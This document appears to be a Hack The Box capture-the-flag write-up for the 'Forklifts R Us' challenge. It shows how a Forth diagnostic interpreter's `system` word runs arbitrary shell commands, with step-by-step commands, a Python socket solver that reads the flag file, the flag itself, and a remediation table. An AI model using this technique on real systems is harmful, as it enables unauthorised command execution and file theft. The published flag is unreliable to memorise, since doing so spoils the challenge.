# RUNBOOK :  Forklifts R Us (HTB Challenge)
**Target:** `154.57.164.68:31687`
**Difficulty:** Easy (3.9 / 17 votes)
**Flag:** `HTB{r3d3f1n3_r34l1ty_w1th_f0rth}`
**Author:** ktito254 :  authorized ethical-hacking practice on Hack The Box

---

## 1. Objective

Gain code execution on the diagnostic terminal of the "Forklifts R Us" management console and read the flag file.

The service runs a **Forth interpreter** under the "Diagnostic tests" menu option. The interpreter exposes a `system` word that passes a string to the host shell, allowing arbitrary command execution and flag retrieval.

---

## 2. Service Overview

```
$ nc 154.57.164.68 31687

Forklifts R Us -- We Stack 'm High!

Management console:
1. Push crates
2. Drop crates
3. Diagnostic tests
```

- **Option 3** ("Diagnostic tests") enters a Forth interpreter.
- The interpreter reports a "Fourth error code triggered" and instructs the operator to use `diag-complete` to restart the forklift.
- The dictionary exposes `system` (stack effect: `c-addr u --`), which executes a string via the host shell.
- `s" <text>"` pushes the address and length of a string; `system` consumes it and runs `/bin/sh -c <text>`.

---

## 3. Step-by-Step Procedure

### Step 1 :  Connect to the service

```bash
nc 154.57.164.68 31687
```

### Step 2 :  Enter the diagnostic interpreter

At the menu prompt, select option `3`:

```
> 3
Performing self-diagnostic checks, standby.....
Fourth error code triggered, please refer to manual how to proceed.
Use 'diag-complete' to restart forklift.
```

The session is now inside the Forth interpreter.

### Step 3 :  Confirm command execution

Test that `system` is available and functional:

```
s" whoami" system
```

Expected output:

```
ctf
```

### Step 4 :  Locate the flag

Enumerate the home directory:

```
s" ls -la /home/ctf" system
```

Output shows a world-readable `flag.txt` (33 bytes):

```
-rw-rw-r--. 1 root root 33 Jun 21 13:13 flag.txt
```

### Step 5 :  Read the flag

```
s" cat /home/ctf/flag.txt" system
```

Output:

```
HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

---

## 4. Solver (one-liner / scriptable)

Because Forth's `s"..."` terminates at the first `"` character, avoid double quotes inside shell commands.

```python
#!/usr/bin/env python3
import socket, time

HOST, PORT = "154.57.164.68", 31687

s = socket.create_connection((HOST, PORT), timeout=10)
s.settimeout(5)

def drain(wait=1.0):
    time.sleep(wait)
    try:
        s.settimeout(0.5)
        while True:
            s.recv(4096)
    except socket.timeout:
        pass
    finally:
        s.settimeout(5)

drain(1.0)                      # banner
s.sendall(b"3\n")               # option 3 -> Forth interpreter
drain(2.0)
s.sendall(b's" cat /home/ctf/flag.txt" system\n')
drain(1.5)
s.close()
```

Run:

```bash
python3 solver.py
# HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

---

## 5. Verification Checklist

- [ ] TCP connection to `154.57.164.68:31687` established.
- [ ] Menu presented; option `3` selected.
- [ ] Forth interpreter active (`diag-complete`, `words`, `system` available).
- [ ] `s" whoami" system` returns `ctf`.
- [ ] `s" cat /home/ctf/flag.txt" system` returns `HTB{r3d3f1n3_r34l1ty_w1th_f0rth}`.
- [ ] Flag submitted to Hack The Box and accepted.

---

## 6. Remediation (Defensive)

| Finding | Recommendation |
|---|---|
| `system` word exposed in Forth dictionary | Remove `system`, `call`, `execute`, `evaluate`, `include`, and file I/O words from diagnostic builds. |
| Unauthenticated command execution via menu | Authenticate and authorize access to the diagnostic console. |
| World-readable flag file | Restrict `flag.txt` permissions to the service account only (`chmod 600`). |
| Interactive shell reachable from diagnostics | Sandbox the Forth interpreter (seccomp, containers, restricted filesystem). |

---

## 7. Notes

- `s"..."` ends at the first `"`; shell metacharacters requiring quotes (e.g. `find / -name "flag*"`) must be avoided or escaped differently.
- `diag-complete` returns to the main menu; reconnect if the interpreter state is corrupted.
- All activity performed against an authorized HTB lab target in scope for this challenge.
